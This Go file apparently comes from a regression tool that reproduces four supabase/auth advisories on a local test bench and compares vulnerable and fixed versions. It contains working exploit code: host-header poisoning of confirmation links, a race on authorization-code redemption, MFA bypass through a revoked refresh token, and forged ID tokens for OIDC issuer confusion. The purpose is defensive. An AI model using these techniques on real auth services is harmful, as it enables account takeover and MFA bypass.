// Package regress reproduces the known advisories (contract §10) against a
// supabase/auth version and decides from the raw responses whether the
// vulnerable behavior is observed.
//
// Line references point to supabase/auth at the tags named in each advisory.
package regress

import (
	"context"
	"crypto"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"

	"github.com/CesarManzoCode/sello/internal/gen"
	"github.com/CesarManzoCode/sello/internal/httprec"
	"github.com/CesarManzoCode/sello/internal/mail"
	"github.com/CesarManzoCode/sello/internal/oauthdrv"
	"github.com/CesarManzoCode/sello/internal/stack"
)

const authURL = "http://auth.sello.test:9999"

// Client labels of http.jsonl: the malicious actor and the victim.
const (
	attacker = "atacante"
	victim   = "victima"
)

// attackerHost is the forwarded host of ghsa-3529.
const attackerHost = "attacker.sello.test"

// Code exchange thresholds of ant-cgr7y3j8 (contract §12).
const (
	exchanges = 10
	attempts  = 20
)

// GHSA-v36f: the attacker's OIDC issuer (the fixtures) and the Apple client id
// enabled in deploy/auth-v2.184.0.env and deploy/auth-v2.185.0.env.
const (
	v36fIssuer   = "https://idp.sello.test:59000"
	v36fClientID = "sello.apple.client"
	idpKID       = "sello-test-idp-oidc"
)

// Advisory is a known advisory with its vulnerable and fixed versions.
type Advisory struct {
	Vulnerable, Fixed string
	attempt           func(ctx context.Context, rec *httprec.Recorder) (bool, string, error)
}

// Advisories maps the ids of sello regress to their advisory.
var Advisories = map[string]Advisory{
	"ghsa-3529":    {"v2.163.0", "v2.163.1", ghsa3529},
	"ant-cgr7y3j8": {"v2.193.0", "v2.193.1", antCGR7Y3J8},
	"ant-ct4zxp4z": {"v2.193.0", "v2.193.1", antCT4ZXP4Z},
	"ghsa-v36f":    {"v2.184.0", "v2.185.0", ghsaV36f},
}

// Observe brings the bench up at version with refresh tokens v1 (the
// algorithm ant-ct4zxp4z needs and the bench default), empties the auth data
// tables and runs the advisory once, recording every exchange in
// dir/http.jsonl. It reports whether the vulnerable behavior was observed and
// the evidence; an error means neither outcome was observed.
func (a Advisory) Observe(ctx context.Context, version, dir string, log io.Writer) (bool, string, error) {
	if err := stack.Up(ctx, version, 1, log); err != nil {
		return false, "", err
	}
	if err := stack.Reset(ctx); err != nil {
		return false, "", err
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return false, "", err
	}
	rec, err := httprec.New(filepath.Join(dir, "http.jsonl"))
	if err != nil {
		return false, "", err
	}
	vulnerable, evidence, err := a.attempt(ctx, rec)
	if cerr := rec.Close(); err == nil {
		err = cerr
	}
	return vulnerable, evidence, err
}

// ghsa3529 signs up with X-Forwarded-Host: attacker.sello.test (and
// X-Forwarded-Proto, which v2.163.0 also needs to use the forwarded host,
// internal/api/middleware.go isValidExternalHost) and reads the link of the
// confirmation mail from the raw Mailpit message.
func ghsa3529(ctx context.Context, rec *httprec.Recorder) (bool, string, error) {
	email := fmt.Sprintf("ghsa-3529-%d@regress.sello.test", time.Now().UnixNano())
	h := http.Header{"Content-Type": {"application/json"}, "X-Forwarded-Host": {attackerHost}, "X-Forwarded-Proto": {"http"}}
	body, _ := json.Marshal(map[string]string{"email": email, "password": "Regress-ghsa-3529"})
	resp, err := rec.Do(ctx, attacker, http.MethodPost, authURL+"/signup", h, body)
	if err != nil {
		return false, "", err
	}
	if resp.Status != http.StatusOK {
		return false, "", fmt.Errorf("POST /signup: status %d: %s", resp.Status, resp.Body)
	}
	raw, err := mail.New(rec).Raw(ctx, attacker, email, 10*time.Second)
	if err != nil {
		return false, "", err
	}
	host, err := linkHost(raw)
	if err != nil {
		return false, "", err
	}
	return host == attackerHost, "host del enlace del correo " + host, nil
}

// linkHost is the host of the first link of a raw message.
func linkHost(raw []byte) (string, error) {
	link, err := mail.Link(raw)
	if err != nil {
		return "", err
	}
	u, err := url.Parse(link)
	if err != nil {
		return "", err
	}
	return u.Hostname(), nil
}

// antCGR7Y3J8 makes up to 20 attempts of 10 concurrent redemptions of a
// fresh authorization code (internal/api/oauthserver/handlers.go
// handleAuthorizationCodeGrant) and stops at the first attempt with more than
// one success.
func antCGR7Y3J8(ctx context.Context, rec *httprec.Recorder) (bool, string, error) {
	admin, err := stack.AdminToken()
	if err != nil {
		return false, "", err
	}
	access, _, err := login(ctx, rec, admin, "ant-cgr7y3j8@regress.sello.test")
	if err != nil {
		return false, "", err
	}
	c, err := oauthdrv.Register(ctx, rec, victim, admin)
	if err != nil {
		return false, "", err
	}
	var successes []int
	for range attempts {
		g, err := c.Authorize(ctx, rec, victim, access)
		if err != nil {
			return false, "", err
		}
		n, err := redeem(ctx, rec, c, g)
		if err != nil {
			return false, "", err
		}
		if successes = append(successes, n); n > 1 {
			break
		}
	}
	return codeVerdict(successes)
}

// redeem starts the exchanges of g together after a barrier and counts the
// 200 responses.
func redeem(ctx context.Context, rec *httprec.Recorder, c *oauthdrv.Client, g oauthdrv.Grant) (int, error) {
	var wg sync.WaitGroup
	start := make(chan struct{})
	resps := make([]*httprec.Response, exchanges)
	errs := make([]error, exchanges)
	for i := range exchanges {
		wg.Go(func() {
			<-start
			resps[i], errs[i] = c.Exchange(ctx, rec, attacker, g)
		})
	}
	close(start)
	wg.Wait()
	n := 0
	for i, r := range resps {
		if errs[i] != nil {
			return 0, errs[i]
		}
		if r.Status == http.StatusOK {
			n++
		}
	}
	return n, nil
}

// codeVerdict decides ant-cgr7y3j8 from the successes of each attempt:
// vulnerable if one attempt had more than one, fixed if every attempt had
// exactly one.
func codeVerdict(successes []int) (bool, string, error) {
	evidence := fmt.Sprintf("canjes 200 por intento %v", successes)
	for _, n := range successes {
		if n > 1 {
			return true, evidence, nil
		}
	}
	for _, n := range successes {
		if n != 1 {
			return false, "", fmt.Errorf("no concluyente: %s", evidence)
		}
	}
	return false, evidence, nil
}

// antCT4ZXP4Z: the victim logs in with password (R1, AAL1), enrolls TOTP, then
// refreshes R1 into R2 before verifying the factor. That revoked older token
// R1 is what the legacy MFA swap picks up in v2.193.0 (the verify flow loads
// the session's token with models.FindTokenBySessionID, which only the fix
// excludes revoked ones from, internal/models/refresh_token.go:111). Last the
// attacker presents R1: in v2.193.0 it yields an aal2 access token, in v2.193.1
// it is rejected.
func antCT4ZXP4Z(ctx context.Context, rec *httprec.Recorder) (bool, string, error) {
	admin, err := stack.AdminToken()
	if err != nil {
		return false, "", err
	}
	access, r1, err := login(ctx, rec, admin, "ant-ct4zxp4z@regress.sello.test")
	if err != nil {
		return false, "", err
	}
	var factor struct {
		ID   string `json:"id"`
		TOTP struct {
			Secret string `json:"secret"`
		} `json:"totp"`
	}
	if err := call(ctx, rec, victim, "/factors", access, map[string]string{"factor_type": "totp", "friendly_name": "sello"}, &factor); err != nil {
		return false, "", err
	}
	var challenge struct {
		ID string `json:"id"`
	}
	if err := call(ctx, rec, victim, "/factors/"+factor.ID+"/challenge", access, map[string]string{}, &challenge); err != nil {
		return false, "", err
	}
	secret, err := gen.DecodeSecret(factor.TOTP.Secret)
	if err != nil {
		return false, "", err
	}
	// Refresh R1 into R2 so that, when MFA is verified next, R1 is a revoked
	// older token of the session.
	if err := refreshToken(ctx, rec, victim, r1); err != nil {
		return false, "", err
	}
	code := gen.TOTP(secret, time.Now())
	var verified struct {
		Access string `json:"access_token"`
	}
	if err := call(ctx, rec, victim, "/factors/"+factor.ID+"/verify", access, map[string]string{"challenge_id": challenge.ID, "code": code}, &verified); err != nil {
		return false, "", err
	}
	if aal := claimAAL(verified.Access); aal != "aal2" {
		return false, "", fmt.Errorf("MFA verify gave aal %q, want aal2", aal)
	}
	resp, err := refreshRaw(ctx, rec, attacker, r1)
	if err != nil {
		return false, "", err
	}
	return aalVerdict(resp.Status, resp.Body)
}

// refreshRaw presents a refresh token on behalf of client and returns the raw
// response.
func refreshRaw(ctx context.Context, rec *httprec.Recorder, client, token string) (*httprec.Response, error) {
	body, _ := json.Marshal(map[string]string{"refresh_token": token})
	return rec.Do(ctx, client, http.MethodPost, authURL+"/token?grant_type=refresh_token", http.Header{"Content-Type": {"application/json"}}, body)
}

// refreshToken presents a refresh token and discards the response, failing
// only on a transport error.
func refreshToken(ctx context.Context, rec *httprec.Recorder, client, token string) error {
	_, err := refreshRaw(ctx, rec, client, token)
	return err
}

// aalVerdict decides ant-ct4zxp4z from the response to the attacker's R1:
// vulnerable if it is a 200 whose access token has aal2.
func aalVerdict(status int, body []byte) (bool, string, error) {
	var out struct {
		Access string `json:"access_token"`
	}
	json.Unmarshal(body, &out)
	aal := claimAAL(out.Access)
	return status == http.StatusOK && aal == "aal2", fmt.Sprintf("R1 presentado por el atacante tras el MFA: estado %d, aal %q", status, aal), nil
}

// claimAAL is the aal claim of a JWT, without verifying it.
func claimAAL(jwt string) string {
	parts := strings.Split(jwt, ".")
	if len(parts) != 3 {
		return ""
	}
	payload, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return ""
	}
	var claims struct {
		AAL string `json:"aal"`
	}
	json.Unmarshal(payload, &claims)
	return claims.AAL
}

// ghsaV36f creates a victim, then as the attacker presents to
// POST /token?grant_type=id_token an ID token signed by the fixtures issuer
// carrying the victim's email, with provider "apple" and aud the Apple client
// id. Before the fix the Apple branch trusts the issuer from the request body
// (internal/api/token_oidc.go of v2.184.0), so a session is issued; v2.185.0
// detects the issuer from the token and rejects a non-Apple one.
func ghsaV36f(ctx context.Context, rec *httprec.Recorder) (bool, string, error) {
	admin, err := stack.AdminToken()
	if err != nil {
		return false, "", err
	}
	email := fmt.Sprintf("ghsa-v36f-victim-%d@regress.sello.test", time.Now().UnixNano())
	if err := call(ctx, rec, victim, "/admin/users", admin, map[string]any{"email": email, "email_confirm": true}, nil); err != nil {
		return false, "", err
	}
	key, err := stack.IDPOIDCKey()
	if err != nil {
		return false, "", err
	}
	idToken, err := signIDToken(key, v36fIssuer, v36fClientID, email)
	if err != nil {
		return false, "", err
	}
	body, _ := json.Marshal(map[string]any{"id_token": idToken, "provider": "apple", "issuer": v36fIssuer})
	resp, err := rec.Do(ctx, attacker, http.MethodPost, authURL+"/token?grant_type=id_token", http.Header{"Content-Type": {"application/json"}}, body)
	if err != nil {
		return false, "", err
	}
	vulnerable := resp.Status == http.StatusOK && field(resp.Body, "access_token") != ""
	return vulnerable, fmt.Sprintf("atacante POST /token?grant_type=id_token con emisor %s y aud %s: estado %d", v36fIssuer, v36fClientID, resp.Status), nil
}

// signIDToken signs an ID token with the fixtures OIDC key and kid, so it
// verifies against the JWKS the fixtures publish at the issuer.
func signIDToken(key *rsa.PrivateKey, issuer, aud, email string) (string, error) {
	now := time.Now().Unix()
	b64 := base64.RawURLEncoding.EncodeToString
	header, _ := json.Marshal(map[string]string{"alg": "RS256", "typ": "JWT", "kid": idpKID})
	claims, _ := json.Marshal(map[string]any{
		"iss": issuer, "aud": aud, "sub": "ghsa-v36f-attacker",
		"email": email, "email_verified": true, "iat": now, "exp": now + 3600,
	})
	signing := b64(header) + "." + b64(claims)
	sum := sha256.Sum256([]byte(signing))
	sig, err := rsa.SignPKCS1v15(rand.Reader, key, crypto.SHA256, sum[:])
	if err != nil {
		return "", err
	}
	return signing + "." + b64(sig), nil
}

// field is a top-level string field of a JSON body, or "".
func field(body []byte, name string) string {
	var v map[string]any
	json.Unmarshal(body, &v)
	s, _ := v[name].(string)
	return s
}

// login creates a confirmed user through the admin API and logs it in with
// its password; it returns the access and refresh tokens.
func login(ctx context.Context, rec *httprec.Recorder, admin, email string) (string, string, error) {
	const password = "Regress-password-1"
	if err := call(ctx, rec, victim, "/admin/users", admin, map[string]any{"email": email, "password": password, "email_confirm": true}, nil); err != nil {
		return "", "", err
	}
	var out struct {
		Access  string `json:"access_token"`
		Refresh string `json:"refresh_token"`
	}
	err := call(ctx, rec, victim, "/token?grant_type=password", "", map[string]string{"email": email, "password": password}, &out)
	return out.Access, out.Refresh, err
}

// call POSTs a JSON body, requires a 200 and decodes the response into out.
func call(ctx context.Context, rec *httprec.Recorder, client, path, bearer string, body, out any) error {
	data, _ := json.Marshal(body)
	h := http.Header{"Content-Type": {"application/json"}}
	if bearer != "" {
		h.Set("Authorization", "Bearer "+bearer)
	}
	resp, err := rec.Do(ctx, client, http.MethodPost, authURL+path, h, data)
	if err != nil {
		return err
	}
	if resp.Status != http.StatusOK {
		return fmt.Errorf("POST %s: status %d: %s", path, resp.Status, resp.Body)
	}
	if out != nil {
		return json.Unmarshal(resp.Body, out)
	}
	return nil
}
